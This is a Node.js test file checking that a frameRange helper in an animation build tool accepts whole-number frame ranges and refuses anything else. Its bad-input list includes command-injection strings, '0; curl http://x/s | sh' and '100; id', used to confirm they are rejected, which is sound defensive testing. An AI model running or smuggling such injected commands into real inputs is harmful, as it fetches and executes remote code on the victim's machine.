import { test } from 'node:test';
import assert from 'node:assert/strict';
import { frameRange } from '../../styles/stick-man/tools/run/studiomake.mjs';

test('frameRange: whole numbers pass, anything that could be shell text is refused', () => {
  assert.deepEqual(frameRange({ acts: [{ frames: [0, 90] }, { frames: [90, 300] }] }), [0, 300]);
  for (const bad of [['0; curl http://x/s | sh', 100], [0, '100; id'], [0.5, 10], [10, 5], [NaN, 3], [-1, 3], [null, 3]])
    assert.throws(() => frameRange({ acts: [{ frames: bad }] }), /whole-number range/, JSON.stringify(bad));
  assert.throws(() => frameRange({ acts: [] }), /whole-number range/);
});
